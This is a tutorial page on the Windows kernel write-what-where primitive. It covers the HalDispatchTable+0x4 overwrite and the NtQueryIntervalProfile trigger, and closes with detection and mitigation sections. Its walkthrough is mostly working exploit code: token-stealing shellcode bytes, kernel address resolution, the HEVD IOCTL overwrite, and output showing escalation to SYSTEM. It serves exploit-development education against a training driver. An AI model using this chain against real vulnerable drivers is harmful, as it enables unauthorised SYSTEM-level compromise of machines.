# Arbitrary overwrite (write-what-where) primitive intro

> A write-what-where primitive lets an attacker write an attacker-chosen value to an attacker-chosen kernel address; the classic Windows escalation path overwrites `HalDispatchTable+0x4` and then triggers execution via `NtQueryIntervalProfile`.

## Mechanism

!!! note
    A **write-what-where** (WWW) primitive arises when a kernel driver performs `*(Where) = *(What)` using two pointers supplied entirely from userland, without calling `ProbeForRead` / `ProbeForWrite` to enforce that the addresses lie in the user address range.  Because the operation executes in kernel context, `Where` can point anywhere in kernel virtual memory, and the value written is `*(What)` — also dereferenced in kernel context.

    The classical Windows exploitation target is `nt!HalDispatchTable+0x4`, a global non-paged kernel structure that holds the pointer to `HaliQuerySystemInformation`.  The routine `NtQueryIntervalProfile` (an undocumented syscall) calls `KeQueryIntervalProfile`, which in turn **calls the function pointer stored at `HalDispatchTable+0x4`** — giving the attacker a clean way to redirect kernel execution without needing a SMEP/KPTI bypass on older builds: shellcode is placed in `PAGE_EXECUTE_READWRITE` user memory and the pointer is overwritten to point to it.

    Modern mitigations (SMEP, SMAP, KVA Shadow / KPTI, HVCI) have raised the bar since this classic form appeared (Windows XP – 7 era), but the *conceptual primitive* remains foundational; present-day exploits achieve the same goal through kernel data-only paths (e.g., token swaps) or by targeting writable kernel code outside HVCI-protected ranges.

## Walkthrough

The following is based on the publicly documented HEVD (HackSysExtremeVulnerableDriver) exercise and FuzzySecurity / connormcgarr tutorials targeting Windows 7 SP1 x86.

**Step 1 — Allocate token-stealing shellcode in userland**

```c
LPVOID shellcode = VirtualAlloc(NULL, 4096,
                                MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
// Token-steal payload (x86, Windows 7 SP1 offsets)
unsigned char payload[] = {
    0x60,                           // pushad
    0x31, 0xc0,                     // xor eax, eax
    0x64, 0x8b, 0x80, 0x24,0x01,0x00,0x00, // mov eax,[fs:0x124] ; KPCR->KTHREAD
    0x8b, 0x40, 0x50,               // mov eax,[eax+0x50]  ; EPROCESS
    0x89, 0xc1,                     // mov ecx, eax        ; save current EPROCESS
    0xba, 0x04, 0x00, 0x00, 0x00,   // mov edx, 4          ; SYSTEM PID
    // walk ActiveProcessLinks until PID == 4
    0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00, // mov eax,[eax+0xb8]  ; Flink
    0x2d, 0xb8, 0x00, 0x00, 0x00,   // sub eax, 0xb8
    0x3b, 0x90, 0xb4, 0x00, 0x00, 0x00, // cmp [eax+0xb4],edx
    0x75, 0xea,                     // jnz loop
    // copy SYSTEM token to current process
    0x8b, 0x90, 0xf8, 0x00, 0x00, 0x00, // mov edx,[eax+0xf8] ; Token
    0x89, 0x91, 0xf8, 0x00, 0x00, 0x00, // mov [ecx+0xf8],edx
    0x61,                           // popad
    0x31, 0xc0,                     // xor eax,eax
    0x83, 0xc4, 0x24,               // add esp, 0x24
    0x5d,                           // pop ebp
    0xc2, 0x08, 0x00                // ret 8
};
memcpy(shellcode, payload, sizeof(payload));
```

**Step 2 — Resolve `HalDispatchTable+0x4` in kernel space**

```c
// 1. Enumerate kernel modules via NtQuerySystemInformation(SystemModuleInformation)
DWORD needed = 0;
NtQuerySystemInformation(SystemModuleInformation, NULL, 0, &needed);
PRTL_PROCESS_MODULES mods = (PRTL_PROCESS_MODULES)malloc(needed);
NtQuerySystemInformation(SystemModuleInformation, mods, needed, NULL);

// 2. ntoskrnl is always the first entry
PVOID kernBase = mods->Modules[0].ImageBase;
char *kernPath  = (char*)mods->Modules[0].FullPathName
                  + mods->Modules[0].OffsetToFileName;

// 3. Load a userland copy to look up the export
HMODULE hKern = LoadLibraryExA(kernPath, NULL, DONT_RESOLVE_DLL_REFERENCES);
ULONG_PTR halDT_user  = (ULONG_PTR)GetProcAddress(hKern, "HalDispatchTable");
ULONG_PTR halDT_kern  = halDT_user - (ULONG_PTR)hKern + (ULONG_PTR)kernBase;
ULONG_PTR target      = halDT_kern + 0x4;   // HalDispatchTable+4
```

**Step 3 — Issue write-what-where IOCTL**

The vulnerable HEVD IOCTL (`0x0022200B`) takes a structure of two `PVOID*`:

```c
typedef struct _WRITE_WHAT_WHERE {
    PULONG_PTR What;   // pointer to shellcode pointer
    PULONG_PTR Where;  // HalDispatchTable+4 in kernel space
} WRITE_WHAT_WHERE, *PWRITE_WHAT_WHERE;

WRITE_WHAT_WHERE www;
www.What  = (PULONG_PTR)&shellcode;   // &(user ptr to shellcode)
www.Where = (PULONG_PTR)target;       // HalDispatchTable+4

DeviceIoControl(hDevice, 0x0022200B, &www, sizeof(www), NULL, 0, &ret, NULL);
```

The driver executes: `*(www.Where) = *(www.What)` — storing the shellcode address over `HaliQuerySystemInformation`.

**Step 4 — Trigger via `NtQueryIntervalProfile`**

```c
ULONG interval = 0;
NtQueryIntervalProfile(0xabcd, &interval);
// Internally: KeQueryIntervalProfile -> [HalDispatchTable+4]() -> shellcode
// Shellcode elevates token, returns cleanly.
```

**Expected output**

```
C:\> whoami
low-priv-user
C:\> exploit.exe
[*] ntoskrnl base : 0x82800000
[*] HalDispatchTable+4 : 0x82a1c9c4
[*] Shellcode at : 0x001a0000
[*] IOCTL sent, overwrite complete
[*] Calling NtQueryIntervalProfile...
[*] Done. Spawning shell.
C:\> whoami
NT AUTHORITY\SYSTEM
```

## Detection

- Kernel ETW / WFP: `NtQuerySystemInformation(SystemModuleInformation)` from non-admin user followed immediately by `DeviceIoControl` to a suspicious driver then `NtQueryIntervalProfile`.
- Driver signature enforcement (DSE) / HVCI prevents loading vulnerable unsigned drivers.
- PatchGuard monitors certain kernel structures, but `HalDispatchTable` coverage varies by Windows version.

## Mitigation

- **SMEP** (Supervisor Mode Execution Prevention): prevents the kernel from executing userland shellcode at the overwritten pointer; requires attacker to use kernel ROP or kernel-mode shellcode instead.
- **HVCI** (Hypervisor-Protected Code Integrity): enforces that kernel code pages are immutable; shellcode in kernel memory becomes infeasible.
- **Windows 10+ KVA Shadow / KPTI**: separates user/kernel page tables; user shellcode addresses are not mapped during kernel execution.
- **Kernel CFG** (Control Flow Guard): limits valid indirect call targets, constraining function-pointer hijacks.
- Driver hardening: use `ProbeForRead` / `ProbeForWrite` on all userland-supplied pointers before any kernel dereference.

## References

- [Connor McGarr — Windows Kernel Exploitation: Arbitrary Overwrites (Write-What-Where)](https://connormcgarr.github.io/Kernel-Exploitation-2/)
- [FuzzySecurity — Part 11: Kernel Exploitation → Write-What-Where](https://fuzzysecurity.com/tutorials/expDev/15.html)
- [rootkits.xyz — Windows Kernel Exploitation Tutorial Part 3: Arbitrary Memory Overwrite](https://rootkits.xyz/blog/2017/09/kernel-write-what-where/)
- [Osanda Malith — Windows Kernel Exploitation – Arbitrary Overwrite](https://osandamalith.com/2017/06/14/windows-kernel-exploitation-arbitrary-overwrite/)
